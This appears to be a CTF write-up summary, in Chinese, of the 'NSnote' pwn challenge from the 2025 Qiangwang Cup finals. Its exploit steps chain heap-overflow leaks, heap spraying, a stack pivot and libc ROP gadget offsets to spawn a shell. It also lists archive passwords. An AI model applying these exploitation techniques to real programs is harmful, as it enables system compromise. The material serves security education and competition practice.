---
赛事: 强网杯（第九届）
年份: 2025
阶段: 决赛
题目: NSnote
方向: Pwn
来源: https://cn-sec.com/archives/4720078.html
抓取时间: 2026-12-13
完整度: 完整
---

# NSnote / AWDU · Pwn

> **注意**：线下赛官方未公开正式题面文本。以下为据公开题解（山警网络空间安全实验室）还原的信息。

## 菜单

```
option >
  0   add     -> enter index / enter read len / content
  1   free    -> enter index
  2   show    -> enter index
  3   edit    -> enter index / content
  4   swap    -> enter index / other index
  5   退出
```

> **附件**：线下赛官方未在 GitHub 公开附件。全部赛题附件由 @雾島风起時 提供，共享于百度网盘 `https://pan.baidu.com/s/53vxptLorTbbBJHrAPchfLw`。RW 题目压缩包密码 `qwb2025_433db40863f4297994e976ae96c78344`，AWDU-fox 压缩包密码 `qwb2025_0beada07e3af90ad163525043a08a425`。

## 分析

- 存在**很明显的溢出**（`add` 时 `read len` 与实际堆块大小不一致）。
- 逻辑框架需要追踪字符串确认。
- 程序地址是**随机**的（PIE + 堆随机），要靠 show 泄 PIE。
- 关键限制：**远程写不了大量数据**，所以不能靠「大量写」盲撞；题目下架后作者改用**堆喷**来构造可控数据。

## 利用步骤

1. `add(0, 0x100 + 0x8000000000000000, b'')` —— 用一个极大的长度（负数回绕）让程序分配/记录异常长度，为后续溢出留出空间。
2. `show(0)` → 泄 PIE：`pie = ru(6) - 0x1220`。
3. 造 3 个堆块：`add(1,0x20)`、`add(2,0x20)`、`add(3,0x20000)`。
4. 用堆喷伪造结构：`edit(2, p64(0) + flat(0x1000, addr)*100)`，`addr = pie + 0x10040`。
5. `edit(1, pay)`，`pay` 先铺三个伪造指针 `addr+0x100 / addr+0x118 / addr+0x130`，再拼 `flat(0x8, puts_got, pie+0x1220, 0x1000, addr)`。
6. `show(0)` 泄 libc：`libc.address = ru(6) - libc.sym['puts']`，并校验 `(libc.address >> 44) == 0x7`。
7. 把 `puts_got` 换成 `environ` 再走一遍，泄栈：`stack = ru(6) - 0x130`。
8. 栈迁移：`pay = flat(addr+0x100, addr+0x118, addr+0x130).ljust(0x100,b'a') + flat(0x100, stack) + b'/bin/sh\0'`，`edit(1, pay)`。
9. 用 `edit(0, flat(rax, 59, rdi, addr+0x110, rsi, 0, syscall))` 布置 execve，`cd(5)` 触发。

libc gadget 偏移（题解原文）：

```
rdi     = libc + 0x102dea
rax     = libc + 0xd4f97
rsi     = libc + 0x53887
syscall = libc + 0x255dd
```

## 脚本

`exp.py` 为完整可运行脚本（来源：山警 WP 原文）。

## flag

> 线下赛题，公开题解未贴出 flag 原文（脚本以 getshell 收尾）。

## 备注

- 出处：https://cn-sec.com/archives/4720078.html 。
- 原文强调：远程无法一次性写大量数据，所以「堆喷」是本地打通后远程能打的关键。
